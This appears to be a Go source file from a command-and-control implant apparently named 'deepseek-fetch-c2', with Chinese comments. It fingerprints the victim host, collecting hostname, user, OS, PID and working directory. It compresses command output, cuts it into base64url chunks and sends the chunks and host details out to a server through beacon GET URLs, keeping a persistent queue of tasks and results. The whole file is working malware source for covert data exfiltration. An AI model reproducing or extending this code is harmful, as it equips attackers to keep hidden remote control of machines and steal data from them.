package main

import (
	"bytes"
	"compress/zlib"
	"encoding/json"
	"fmt"
	"math/rand"
	"net/url"
	"os"
	"os/user"
	"runtime"
	"strconv"
	"strings"
	"time"

	"deepseek-fetch-c2/internal/proto"
)

const chunkChars = 450 // 每个分片承载的 b64url 字符数(约 337 字节原始数据)

// ChunkQueue 是一个待回传结果的分片队列。
type ChunkQueue struct {
	Rid     string   `json:"rid"`
	Tid     string   `json:"tid"`
	Chunks  []string `json:"chunks"`
	Enc     string   `json:"enc,omitempty"` // "z" 表示分片是 zlib 压缩后的数据
	Pending []int    `json:"pending"`       // 尚未成功送达的分片下标
}

// ChunkRef 是一个待上传分片的只读快照。
type ChunkRef struct {
	RID   string
	TID   string
	Idx   int
	Total int
	D     string
	Enc   string
}

type persistedState struct {
	CID             string            `json:"cid"`
	Seq             int               `json:"seq"`
	Queues          []*ChunkQueue     `json:"queues"`
	PendingTask     *proto.Task       `json:"pending_task,omitempty"`
	History         map[string]string `json:"history"`
	BeaconsSinceReg int               `json:"beacons_since_register"`
}

func trimSlash(s string) string { return strings.TrimRight(s, "/") }

func newCID() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 7)
	for i := range b {
		b[i] = alphabet[rand.Intn(len(alphabet))]
	}
	return "a" + string(b)
}

func (im *Implant) loadState() {
	b, err := os.ReadFile(im.StatePath)
	if err != nil {
		return
	}
	var st persistedState
	if json.Unmarshal(b, &st) != nil {
		return
	}
	im.CID = st.CID
	im.Seq = st.Seq
	im.Queues = st.Queues
	im.PendingTask = st.PendingTask
	if st.History != nil {
		im.History = st.History
	}
	im.BeaconsSinceReg = st.BeaconsSinceReg
}

func (im *Implant) saveState() {
	st := persistedState{
		CID: im.CID, Seq: im.Seq, Queues: im.Queues,
		PendingTask: im.PendingTask, History: im.History,
		BeaconsSinceReg: im.BeaconsSinceReg,
	}
	b, _ := json.MarshalIndent(st, "", " ")
	tmp := im.StatePath + ".tmp"
	if err := os.WriteFile(tmp, b, 0o600); err == nil {
		_ = os.Rename(tmp, im.StatePath)
	}
}

func (im *Implant) hostInfo() proto.HostInfo {
	hostname, _ := os.Hostname()
	username := ""
	if u, err := user.Current(); err == nil {
		username = u.Username
	}
	if username == "" {
		username = os.Getenv("USER")
	}
	cwd, _ := os.Getwd()
	return proto.HostInfo{
		Hostname: hostname,
		User:     username,
		OS:       runtime.GOOS,
		Arch:     runtime.GOARCH,
		PID:      os.Getpid(),
		Cwd:      cwd,
		Runtime:  runtime.Version(),
		Interval: im.Interval,
		Implant:  "v2-go",
	}
}

func (im *Implant) hostInfoB64() string {
	b, _ := json.Marshal(im.hostInfo())
	return proto.B64URLEncode(b)
}

// enqueueResult 把命令输出压缩(可压时)后切成 b64url 分片入队。
func (im *Implant) enqueueResult(tid string, raw []byte) {
	enc := ""
	payload := raw
	if len(raw) > 64 {
		var buf bytes.Buffer
		zw := zlib.NewWriter(&buf)
		_, _ = zw.Write(raw)
		_ = zw.Close()
		if buf.Len() < len(raw) {
			enc = "z"
			payload = buf.Bytes()
		}
	}
	b64 := proto.B64URLEncode(payload)
	chunks := make([]string, 0, (len(b64)+chunkChars-1)/chunkChars)
	for i := 0; i < len(b64); i += chunkChars {
		end := i + chunkChars
		if end > len(b64) {
			end = len(b64)
		}
		chunks = append(chunks, b64[i:end])
	}
	if len(chunks) == 0 {
		chunks = []string{""}
	}
	pending := make([]int, len(chunks))
	for i := range pending {
		pending[i] = i
	}
	rid := fmt.Sprintf("%d%d", time.Now().UnixMilli()%1000000, 10+rand.Intn(90))
	im.Queues = append(im.Queues, &ChunkQueue{
		Rid: rid, Tid: tid, Chunks: chunks, Enc: enc, Pending: pending,
	})
	im.History[tid] = proto.B64URLEncode(raw)
	if len(im.History) > 100 {
		for k := range im.History {
			if len(im.History) <= 100 {
				break
			}
			delete(im.History, k)
		}
	}
	im.saveState()
}

// peekChunks 不动队列，取最多 k 个待上传分片。
func (im *Implant) peekChunks(k int) []ChunkRef {
	var out []ChunkRef
	for _, q := range im.Queues {
		for _, idx := range q.Pending {
			if len(out) >= k {
				return out
			}
			if idx < 0 || idx >= len(q.Chunks) {
				continue
			}
			out = append(out, ChunkRef{
				RID: q.Rid, TID: q.Tid, Idx: idx, Total: len(q.Chunks),
				D: q.Chunks[idx], Enc: q.Enc,
			})
		}
		if len(out) >= k {
			break
		}
	}
	return out
}

// consumeChunk 在分片确认送达后从 pending 移除。
func (im *Implant) consumeChunk(rid string, idx int) {
	for qi, q := range im.Queues {
		if q.Rid != rid {
			continue
		}
		np := q.Pending[:0]
		for _, p := range q.Pending {
			if p != idx {
				np = append(np, p)
			}
		}
		q.Pending = np
		if len(q.Pending) == 0 {
			im.Queues = append(im.Queues[:qi], im.Queues[qi+1:]...)
		}
		break
	}
	im.saveState()
}

type beaconPair struct {
	URL   string
	Chunk *ChunkRef
	Seq   int
}

// buildURLs 为本轮分片（或空 beacon）构造 GET URL，同时推进 seq / 注册计数。
func (im *Implant) buildURLs(chunks []ChunkRef) []beaconPair {
	sendHost := im.BeaconsSinceReg >= im.RegisterEvery
	if len(chunks) == 0 {
		chunks = []ChunkRef{{}}
	}
	pairs := make([]beaconPair, 0, len(chunks))
	for i, ch := range chunks {
		im.Seq++
		q := url.Values{}
		q.Set("i", im.CID)
		q.Set("s", strconv.Itoa(im.Seq))
		if sendHost && i == 0 {
			q.Set("h", im.hostInfoB64())
		}
		if ch.RID != "" {
			q.Set("rid", ch.RID)
			q.Set("c", strconv.Itoa(ch.Idx))
			q.Set("n", strconv.Itoa(ch.Total))
			q.Set("d", ch.D)
			q.Set("t", ch.TID)
			if ch.Enc == "z" {
				q.Set("z", "1")
			}
		}
		u := im.Server + proto.BeaconPath + "?" + q.Encode()
		var cp *ChunkRef
		if ch.RID != "" {
			c2 := ch
			cp = &c2
		}
		pairs = append(pairs, beaconPair{URL: u, Chunk: cp, Seq: im.Seq})
	}
	if sendHost {
		im.BeaconsSinceReg = 0
	} else {
		im.BeaconsSinceReg++
	}
	im.saveState()
	return pairs
}
